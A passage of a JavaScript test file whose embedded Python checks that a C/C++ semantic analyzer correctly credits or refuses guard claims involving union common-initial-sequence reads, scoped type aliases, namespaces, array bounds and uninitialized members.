    and is_ref(cm(s11_l3, "d == C.u.b")["claim_results"][1])
)

print(json.dumps(res))
`));
  const expectedR38Keys = [
    "r38_m1_cis_inclass_init_no_crash",
    "r38_m2_implicit_struct_default_init_union_member",
    "r38_m3_unnamed_bitfield_aggr_init_alignment",
    "r38_m4_array_bounds_preserved_in_cis",
    "r38_m5_record_packing_and_alignment_attrs_refused",
    "r38_m6_explicit_auto_spec_collision_fail_closed",
    "r38_m7_cpp17_ast_sequencing_plus_vs_comma",
    "r38_m8_memoized_budgeted_cis_dag",
    "r38_l1_auto_template_suffixes_and_3bools",
    "r38_l2_alignof_bitfield_width_cis",
    "r38_l3_struct_inclass_union_default_init_expr",
  ];
  for (const k of expectedR38Keys) {
    assert.equal(out[k], true, `R38 regression failed: ${k}`);
  }
});

test("Phase 18 Review R39 regression suite: direct base-class aggregate InitListExpr slot offset and distinct-element array types rejected in CIS", () => {
  const out = JSON.parse(py(`
import json, subprocess
from vericull import semantic as SEM

def cm(src, needle, lang="cpp", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r): return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"
def is_ref(r):  return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

res = {}

# M1: Aggregate with empty direct base class before union field: active C.u.b CREDITED, inactive C.u.a REFUSED,
# and UB base-class default initializer REFUSED!
s1_e2e = (
    "union U { int a; int b; };\\n"
    "struct Empty {};\\n"
    "struct D : Empty { U u; };\\n"
    "static const D C = {{}, {.b = 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
s1_bad_base = (
    "union U { int a; int b; };\\n"
    "struct BadBase { int x = ((2147483647 + 1) < 0); };\\n"
    "struct D : BadBase { U u; };\\n"
    "static const D C = {{}, {.b = 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
res["r39_m1_base_class_aggr_union_slot_offset"] = (
    is_cred(cm(s1_e2e, "d == C.u.b")["claim_results"][1])
    and is_ref(cm(s1_e2e, "d == C.u.a")["claim_results"][1])
    and is_ref(cm(s1_bad_base, "d == C.u.b")["claim_results"][1])
)

# M2: Distinct-element array types I[2][3] vs J[2][3] are NOT layout-compatible in CIS (even though I and J are!);
# same-element I[2][3] vs I[2][3] AND non-array I vs J ARE layout-compatible!
s2_bad_arr = (
    "struct I { int k; };\\nstruct J { int k; };\\n"
    "struct A { I arr[2][3]; int v; };\\nstruct B { J arr[2][3]; int v; };\\n"
    "union U { A a; B b; };\\nstatic const U C{{{}, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
s2_ok_same_arr = (
    "struct I { int k; };\\n"
    "struct A { I arr[2][3]; int v; };\\nstruct B { I arr[2][3]; int v; };\\n"
    "union U { A a; B b; };\\nstatic const U C{{{}, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
s2_ok_struct = (
    "struct I { int k; };\\nstruct J { int k; };\\n"
    "struct A { I s; int v; };\\nstruct B { J s; int v; };\\n"
    "union U { A a; B b; };\\nstatic const U C{{{}, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
res["r39_m2_distinct_element_array_types_rejected_in_cis"] = (
    is_ref(cm(s2_bad_arr, "d == C.b.v")["claim_results"][1])
    and is_cred(cm(s2_ok_same_arr, "d == C.b.v")["claim_results"][1])
    and is_cred(cm(s2_ok_struct, "d == C.b.v")["claim_results"][1])
)

print(json.dumps(res))
`));
  assert.equal(out.r39_m1_base_class_aggr_union_slot_offset, true, "R39 M1 failed");
  assert.equal(out.r39_m2_distinct_element_array_types_rejected_in_cis, true, "R39 M2 failed");
});

test("Phase 18 Review R40 regression suite: lexical-scope canonical type identity for array/pointer/nested aliases in CIS", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

def cm(src, needle, lang="cpp", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r): return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"
def is_ref(r):  return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

res = {}

# R40-M1a: Two classes alias T to DIFFERENT records I vs J (with a global struct T too!) -> C.b.v MUST be refused, C.a.v credited!
s_diff_alias = (
    "struct T { int z; };\\nstruct I { int k; };\\nstruct J { int k; };\\n"
    "struct A { using T = I; T arr[2][3]; int v; };\\n"
    "struct B { typedef J T; T arr[2][3]; int v; };\\n"
    "union U { A a; B b; };\\nstatic const U C{{{}, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
res["r40_m1a_different_scoped_alias_same_spelling_refused"] = (
    is_ref(cm(s_diff_alias, "d == C.b.v")["claim_results"][1])
    and is_cred(cm(s_diff_alias, "d == C.a.v")["claim_results"][1])
)

# R40-M1b: One class uses scoped alias T = I, other uses I directly -> identical I[2][3] -> C.b.v MUST be credited!
s_same_alias = (
    "struct T { int z; };\\nstruct I { int k; };\\n"
    "struct A { using T = I; T arr[2][3]; int v; };\\n"
    "struct B { I arr[2][3]; int v; };\\n"
    "union U { A a; B b; };\\nstatic const U C{{{}, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
res["r40_m1b_alias_vs_direct_same_record_credited"] = (
    is_cred(cm(s_same_alias, "d == C.b.v")["claim_results"][1])
    and is_cred(cm(s_same_alias, "d == C.a.v")["claim_results"][1])
)

# R40-M1c: Chained array typedef (using Row = I[3]; Row arr[2]) vs direct I arr[2][3] credited;
# distinct class-nested structs (A::K vs B::K) refused for arrays; pointer-to-alias T*p refused when T differs!
s_row_alias = (
    "struct I { int k; };\\n"
    "struct A { using LocalI = I; using Row = LocalI[3]; Row arr[2]; int v; };\\n"
    "struct B { I arr[2][3]; int v; };\\n"
    "union U { A a; B b; };\\nstatic const U C{{{}, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
s_nested_diff = (
    "struct A { struct K { int x; }; K arr[2]; int v; };\\n"
    "struct B { struct K { int x; }; K arr[2]; int v; };\\n"
    "union U { A a; B b; };\\nstatic const U C{{{}, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
s_ptr_alias = (
    "struct T { int z; };\\nstruct I { int k; };\\nstruct J { int k; };\\n"
    "struct A { using T = I; T *p; int v; };\\n"
    "struct B { using T = J; T *p; int v; };\\n"
    "union U { A a; B b; };\\nstatic const U C{{0, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
res["r40_m1c_chained_array_typedef_nested_struct_and_ptr_alias"] = (
    is_cred(cm(s_row_alias, "d == C.b.v")["claim_results"][1])
    and is_ref(cm(s_nested_diff, "d == C.b.v")["claim_results"][1])
    and is_ref(cm(s_ptr_alias, "d == C.b.v")["claim_results"][1])
)

print(json.dumps(res))
`));
  for (const k of [
    "r40_m1a_different_scoped_alias_same_spelling_refused",
    "r40_m1b_alias_vs_direct_same_record_credited",
    "r40_m1c_chained_array_typedef_nested_struct_and_ptr_alias",
  ]) {
    assert.equal(out[k], true, `R40 regression failed: ${k}`);
  }
});

test("Phase 18 Review R41 regression suite: relative qualified lookup, inherited base alias, out-of-line nested class, inline/unnamed namespace + Clang 21 CIS oracle", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

def cm(src, needle, lang="cpp", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r): return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"
def is_ref(r):  return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

res = {}

# R41-M1a: Relative qualified name Q::V[2] inside Outer vs ::Q::V[2] -> REFUSED; matching Outer::Q::V[2] -> CREDITED!
s_rel_bad = (
    "namespace Q { struct V { int x; }; }\\n"
    "struct Outer { struct Q { struct V { int x; }; };\\n"
    "  struct A { Q::V arr[2]; int v; };\\n"
    "  struct B { ::Q::V arr[2]; int v; }; };\\n"
    "union U { Outer::A a; Outer::B b; };\\nstatic const U C{{{}, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
s_rel_ok = (
    "namespace Q { struct V { int x; }; }\\n"
    "struct Outer { struct Q { struct V { int x; }; };\\n"
    "  struct A { Q::V arr[2]; int v; };\\n"
    "  struct B { Outer::Q::V arr[2]; int v; }; };\\n"
    "union U { Outer::A a; Outer::B b; };\\nstatic const U C{{{}, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
res["r41_m1a_relative_qualified_name"] = (
    is_ref(cm(s_rel_bad, "d == C.b.v")["claim_results"][1])
    and is_cred(cm(s_rel_bad, "d == C.a.v")["claim_results"][1])
    and is_cred(cm(s_rel_ok, "d == C.b.v")["claim_results"][1])
)

# R41-M1b: Inherited base-class alias Base::T* vs ::T* -> REFUSED; Base::T* vs I* -> CREDITED!
s_inh_bad = (
    "struct T { int z; };\\nstruct I { int k; };\\n"
    "struct Base { using T = I; };\\n"
    "struct A : Base { T *p; int v; };\\n"
    "struct B { ::T *p; int v; };\\n"
    "union U { A a; B b; };\\nstatic const U C{{{}, 0, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
s_inh_ok = (
    "struct T { int z; };\\nstruct I { int k; };\\n"
    "struct Base { using T = I; };\\n"
    "struct A : Base { T *p; int v; };\\n"
    "struct B { I *p; int v; };\\n"
    "union U { A a; B b; };\\nstatic const U C{{{}, 0, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
res["r41_m1b_inherited_base_alias"] = (
    is_ref(cm(s_inh_bad, "d == C.b.v")["claim_results"][1])
    and is_cred(cm(s_inh_bad, "d == C.a.v")["claim_results"][1])
    and is_cred(cm(s_inh_ok, "d == C.b.v")["claim_results"][1])
)

# R41-M1c: Out-of-line nested class Outer::A using Outer::T* vs ::T* -> REFUSED; vs I* -> CREDITED!
s_ool_bad = (
    "struct T { int z; };\\nstruct I { int k; };\\n"
    "struct Outer { using T = I; struct A; };\\n"
    "struct Outer::A { T *p; int v; };\\n"
    "struct B { ::T *p; int v; };\\n"
    "union U { Outer::A a; B b; };\\nstatic const U C{{0, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
s_ool_ok = (
    "struct T { int z; };\\nstruct I { int k; };\\n"
    "struct Outer { using T = I; struct A; };\\n"
    "struct Outer::A { T *p; int v; };\\n"
    "struct B { I *p; int v; };\\n"
    "union U { Outer::A a; B b; };\\nstatic const U C{{0, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
res["r41_m1c_out_of_line_nested_class"] = (
    is_ref(cm(s_ool_bad, "d == C.b.v")["claim_results"][1])
    and is_cred(cm(s_ool_bad, "d == C.a.v")["claim_results"][1])
    and is_cred(cm(s_ool_ok, "d == C.b.v")["claim_results"][1])
)

# R41-M1d: inline namespace V1 & unnamed namespace V* vs ::V* -> REFUSED; matching V1::V* -> CREDITED!
s_inl_bad = (
    "struct V { int z; };\\n"
    "namespace N { inline namespace V1 { struct V { int k; }; }\\n"
    "  struct A { V *p; int v; }; }\\n"
    "struct B { ::V *p; int v; };\\n"
    "union U { N::A a; B b; };\\nstatic const U C{{0, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
s_inl_ok = (
    "struct V { int z; };\\n"
    "namespace N { inline namespace V1 { struct V { int k; }; }\\n"
    "  struct A { V *p; int v; }; }\\n"
    "struct B { N::V1::V *p; int v; };\\n"
    "union U { N::A a; B b; };\\nstatic const U C{{0, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
s_anon_bad = (
    "struct V { int z; };\\n"
    "namespace N { namespace { struct V { int k; }; }\\n"
    "  struct A { V *p; int v; }; }\\n"
    "struct B { ::V *p; int v; };\\n"
    "union U { N::A a; B b; };\\nstatic const U C{{0, 1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); }\\n"
)
res["r41_m1d_inline_and_unnamed_namespace"] = (
    is_ref(cm(s_inl_bad, "d == C.b.v")["claim_results"][1])
    and is_cred(cm(s_inl_bad, "d == C.a.v")["claim_results"][1])
    and is_cred(cm(s_inl_ok, "d == C.b.v")["claim_results"][1])
    and is_ref(cm(s_anon_bad, "d == C.b.v")["claim_results"][1])
)

print(json.dumps(res))
`));
  for (const k of [
    "r41_m1a_relative_qualified_name",
    "r41_m1b_inherited_base_alias",
    "r41_m1c_out_of_line_nested_class",
    "r41_m1d_inline_and_unnamed_namespace",
  ]) {
    assert.equal(out[k], true, `R41 regression failed: ${k}`);
  }
});

test("Phase 18 Review R42 regression suite: exact-site in-place Clang 21 CIS oracle immune to same-block post-access shadowing and file-scope initializers", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

def cm(src, needle, lang="cpp", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r): return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"
def is_ref(r):  return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

res = {}

# R42-M1a: Valid CIS read C.b.v followed LATER in the SAME block by shadowing 'int C = 0;' MUST be credited (NOT falsely refused!)
s_shadow_ok = (
    "struct A { int v; };\\nstruct B { int v; };\\n"
    "union U { A a; B b; };\\nstatic const U C{{1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); int C = 0; (void)C; }\\n"
)
# Paired negative control: invalid CIS read C.b.v followed by 'int C = 0;' MUST STILL be refused!
s_shadow_bad = (
    "struct A { double v; };\\nstruct B { int v; };\\n"
    "union U { A a; B b; };\\nstatic const U C{{1.0}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); int C = 0; (void)C; }\\n"
)
res["r42_m1a_same_block_post_access_shadowing"] = (
    is_cred(cm(s_shadow_ok, "d == C.b.v")["claim_results"][1])
    and is_ref(cm(s_shadow_bad, "d == C.b.v")["claim_results"][1])
)

# R42-M1b: Arrow (&C)->b.v and array CA[0].u.b.v CIS reads followed by post-access shadowing in SAME block -> valid CREDITED, invalid REFUSED!
s_arrow_ok = (
    "struct A { int v; };\\nstruct B { int v; };\\n"
    "union U { A a; B b; };\\nstatic const U C{{1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); int C = 0; (void)C; }\\n"
)
s_arr_ok = (
    "struct A { int v; };\\nstruct B { int v; };\\n"
    "union U { A a; B b; };\\nstruct W { U u; };\\nstatic const W CA[1]{{{{{1}}}}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); int CA = 0; (void)CA; }\\n"
)
s_arr_bad = (
    "struct A { double v; };\\nstruct B { int v; };\\n"
    "union U { A a; B b; };\\nstruct W { U u; };\\nstatic const W CA[1]{{{{{1.0}}}}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ if(!ok(d))return; note(d); int CA = 0; (void)CA; }\\n"
)
res["r42_m1b_arrow_and_array_post_access_shadowing"] = (
    is_cred(cm(s_arrow_ok, "d == (&C)->b.v")["claim_results"][1])
    and is_cred(cm(s_arr_ok, "d == CA[0].u.b.v")["claim_results"][1])
    and is_ref(cm(s_arr_bad, "d == CA[0].u.b.v")["claim_results"][1])
)

# R42-M1c / R43-L1: Identical record pair (U/A/B) and identical spelling 'C.b.v' at TWO distinct declarations/positions
# MUST trigger 2 separate Clang CIS oracle invocations (proving cache key includes root_decl_id + byte span, NOT just record IDs + spelling)!
orig_sub = SEM._run_bounded_subprocess
cis_oracle_calls = []
def _counting_sub(cmd, *a, **kw):
    ib = kw.get("input_bytes", a[0] if a else b"")
    if isinstance(ib, (bytes, bytearray)) and b"__vc_cis_rm_" in ib:
        cis_oracle_calls.append(ib)
    return orig_sub(cmd, *a, **kw)

s_same_rec_two_decls = (
    "struct A { int v; };\\nstruct B { int v; };\\nunion U { A a; B b; };\\n"
    "static const U C{{1}};\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ int y = C.b.v; (void)y; { static const U C{{1}}; if(!ok(d))return; note(d); } }\\n"
)
SEM._run_bounded_subprocess = _counting_sub
try:
    r_same_rec = cm(s_same_rec_two_decls, "d == C.b.v")["claim_results"][1]
finally:
    SEM._run_bounded_subprocess = orig_sub
res["r42_m1c_cache_key_binds_site_and_decl_id"] = (
    is_cred(r_same_rec) and len(cis_oracle_calls) == 2
)

# R43-M1: Unevaluated CXXNoexceptExpr (static_assert(noexcept(C.b.v)) and file-scope static const bool) NEVER triggers false CIS/UB refusal!
s_noexcept_ok = (
    "struct A { int v; };\\nstruct B { int v; };\\nunion U { A a; B b; };\\n"
    "static const U C{{1}};\\n"
    "static const bool NOEX = noexcept(C.b.v);\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ static_assert(noexcept(C.b.v)); (void)NOEX; if(!ok(d))return; note(d); }\\n"
)
res["r43_m1_unevaluated_cxxnoexcept_not_refused"] = (
    is_cred(cm(s_noexcept_ok, "d == C.b.v")["claim_results"][1])
)

# R43-M2: File-scope 'static const int V = C.b.v;' referenced in f(): valid CIS CREDITED, invalid CIS REFUSED, UB in C's init REFUSED!
s_file_cis_ok = (
    "struct A { int v; };\\nstruct B { int v; };\\nunion U { A a; B b; };\\n"
    "static const U C{{1}};\\n"
    "static const int V = C.b.v;\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)V; if(!ok(d))return; note(d); }\\n"
)
s_file_cis_bad = (
    "struct A { double v; };\\nstruct B { int v; };\\nunion U { A a; B b; };\\n"
    "static const U C{{1.0}};\\n"
    "static const int V = C.b.v;\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)V; if(!ok(d))return; note(d); }\\n"
)
s_file_cis_ub_root = (
    "struct A { int v; };\\nstruct B { int v; };\\nunion U { A a; B b; };\\n"
    "static const U C{{(2147483647 + 1) < 0}};\\n"
    "static const int V = C.b.v;\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)V; if(!ok(d))return; note(d); }\\n"
)
res["r43_m2_file_scope_cis_member_init"] = (
    is_cred(cm(s_file_cis_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_file_cis_bad, "d == 1")["claim_results"][1])
    and is_ref(cm(s_file_cis_ub_root, "d == 1")["claim_results"][1])
)

# R44-M1: Trailing ArraySubscriptExpr in static/const initializer (t.a[0], C.b.a[0]):
# in-bounds CREDITED, out-of-bounds (t.a[2], C.b.a[2]) REFUSED, invalid CIS C.b.a[0] REFUSED!
s_arr_trail_ok = (
    "struct T { int a[2]; };\\nstatic const T t{{1, 2}};\\n"
    "static const int v = t.a[0];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)v; if(!ok(d))return; note(d); }\\n"
)
s_arr_trail_oob = (
    "struct T { int a[2]; };\\nstatic const T t{{1, 2}};\\n"
    "static const int v = t.a[2];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)v; if(!ok(d))return; note(d); }\\n"
)
s_cis_arr_ok = (
    "struct A { int a[2]; };\\nstruct B { int a[2]; };\\nunion U { A a; B b; };\\n"
    "static const U C{{{1, 2}}};\\nstatic const int v = C.b.a[0];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)v; if(!ok(d))return; note(d); }\\n"
)
s_cis_arr_oob = (
    "struct A { int a[2]; };\\nstruct B { int a[2]; };\\nunion U { A a; B b; };\\n"
    "static const U C{{{1, 2}}};\\nstatic const int v = C.b.a[2];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)v; if(!ok(d))return; note(d); }\\n"
)
s_cis_arr_bad = (
    "struct A { double a[2]; };\\nstruct B { int a[2]; };\\nunion U { A a; B b; };\\n"
    "static const U C{{{1.0, 2.0}}};\\nstatic const int v = C.b.a[0];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)v; if(!ok(d))return; note(d); }\\n"
)
res["r44_m1_trailing_array_subscript_init_paired"] = (
    is_cred(cm(s_arr_trail_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_arr_trail_oob, "d == 1")["claim_results"][1])
    and is_cred(cm(s_cis_arr_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_cis_arr_oob, "d == 1")["claim_results"][1])
    and is_ref(cm(s_cis_arr_bad, "d == 1")["claim_results"][1])
)

# R44-M2: Function-local automatic const U c{{1}} read inside aggregate static const S s{c.b.v}:
# valid CIS CREDITED, invalid CIS REFUSED, mutable non-const local U c REFUSED!
s_aggr_loc_ok = (
    "struct A { int v; };\\nstruct B { int v; };\\nunion U { A a; B b; };\\n"
    "struct S { int x; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const U c{{1}}; static const S s{c.b.v}; (void)s; if(!ok(d))return; note(d); }\\n"
)
s_aggr_loc_bad = (
    "struct A { double v; };\\nstruct B { int v; };\\nunion U { A a; B b; };\\n"
    "struct S { int x; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const U c{{1.0}}; static const S s{c.b.v}; (void)s; if(!ok(d))return; note(d); }\\n"
)
s_aggr_loc_mut = (
    "struct A { int v; };\\nstruct B { int v; };\\nunion U { A a; B b; };\\n"
    "struct S { int x; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ U c{{1}}; static const S s{c.b.v}; (void)s; if(!ok(d))return; note(d); }\\n"
)
res["r44_m2_initlist_propagates_in_fn_body_for_local_const_cis"] = (
    is_cred(cm(s_aggr_loc_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_aggr_loc_bad, "d == 1")["claim_results"][1])
    and is_ref(cm(s_aggr_loc_mut, "d == 1")["claim_results"][1])
)

# R45-M1: Automatic const object with empty user ctor leaving int a[2] uninitialized MUST be REFUSED;
# paired controls: ctor initializing a{}, in-class init a[2]={1,2}, and static-storage zero-init MUST be CREDITED!
s_r45_uninit = (
    "struct T { int a[2]; T() {} };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t; static const int v = t.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r45_ctor_init = (
    "struct T { int a[2]; T() : a{} {} };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t; static const int v = t.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r45_inclass_init = (
    "struct T { int a[2] = {1, 2}; T() {} };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t; static const int v = t.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r45_nested_uninit = (
    "struct Inner { int x; Inner() {} };\\nstruct Outer { Inner u; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const Outer o{}; static const int v = o.u.x; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r45_static_zero = (
    "struct T { int a[2]; T() {} };\\nstatic const T t;\\n"
    "static const int v = t.a[0];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)v; if(!ok(d))return; note(d); }\\n"
)
res["r45_m1_automatic_uninit_member_refused_init_credited"] = (
    is_ref(cm(s_r45_uninit, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r45_ctor_init, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r45_inclass_init, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r45_nested_uninit, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r45_static_zero, "d == 1")["claim_results"][1])
)

# R45-L1: Pointer-element fixed array int *p[2] in-bounds CREDITED, out-of-bounds REFUSED, pointer-to-array int (*pp)[2] REFUSED!
s_r45_ptr_arr_ok = (
    "struct T { int *p[2]; };\\nstatic const T t{};\\n"
    "static int *const q = t.p[0];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r45_ptr_arr_oob = (
    "struct T { int *p[2]; };\\nstatic const T t{};\\n"
    "static int *const q = t.p[2];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r45_ptr_to_arr = (
    "struct T { int (*pp)[2]; };\\nstatic const T t{};\\n"
    "static const int v = t.pp[0][0];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)v; if(!ok(d))return; note(d); }\\n"
)
res["r45_l1_pointer_element_array_allowed_ptr_to_array_refused"] = (
    is_cred(cm(s_r45_ptr_arr_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r45_ptr_arr_oob, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r45_ptr_to_arr, "d == 1")["claim_results"][1])
)

# R46-L1: Non-aggregate with implicit or inline-defaulted default ctor value-initialized via const T t{}
# (zeroing: true in Clang 21) MUST be CREDITED; out-of-line T::T() = default (user-provided) MUST be REFUSED!
s_r46_l1_priv = (
    "struct T { private: int x; public: int a[2]; };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static const int v = t.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r46_l1_def = (
    "struct T { int a[2]; T() = default; T(int){} };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static const int v = t.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
s_r46_l1_ool_def = (
    "struct T { int a[2]; T(); };\\nT::T() = default;\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t{}; static const int v = t.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
res["r46_l1_clang_zeroing_nonaggregate_value_init"] = (
    is_cred(cm(s_r46_l1_priv, "d == 1")["claim_results"][1])
    and is_cred(cm(s_r46_l1_def, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r46_l1_ool_def, "d == 1")["claim_results"][1])
)

# R46-L2: Unnamed bit-field padding (unsigned : 0;) alongside ctor-initialized a{} MUST be CREDITED!
s_r46_l2_pad = (
    "struct T { unsigned : 0; int a[2]; T() : a{} {} };\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ const T t; static const int v = t.a[0]; (void)v; if(!ok(d))return; note(d); }\\n"
)
res["r46_l2_unnamed_bitfield_padding_not_refused"] = (
    is_cred(cm(s_r46_l2_pad, "d == 1")["claim_results"][1])
)

# R46-L3: Outermost fixed array of pointers-to-array int (*pa[2])[3] in-bounds pa[1] CREDITED,
# OOB pa[2] REFUSED, and pointer-to-array int (*(*pp)[2])[3] REFUSED!
s_r46_l3_ok = (
    "struct T { int (*pa[2])[3]; };\\nstatic const T t{};\\n"
    "static int (*const q)[3] = t.pa[1];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r46_l3_oob = (
    "struct T { int (*pa[2])[3]; };\\nstatic const T t{};\\n"
    "static int (*const q)[3] = t.pa[2];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)q; if(!ok(d))return; note(d); }\\n"
)
s_r46_l3_ptr = (
    "struct T { int (*(*pp)[2])[3]; };\\nstatic const T t{};\\n"
    "static int (*const q)[3] = (*t.pp)[0];\\n"
    "void note(int);\\nint ok(int x){ return x == 1; }\\n"
    "void f(int d){ (void)q; if(!ok(d))return; note(d); }\\n"
)
res["r46_l3_outermost_array_of_ptr_to_array"] = (
    is_cred(cm(s_r46_l3_ok, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r46_l3_oob, "d == 1")["claim_results"][1])
    and is_ref(cm(s_r46_l3_ptr, "d == 1")["claim_results"][1])
)

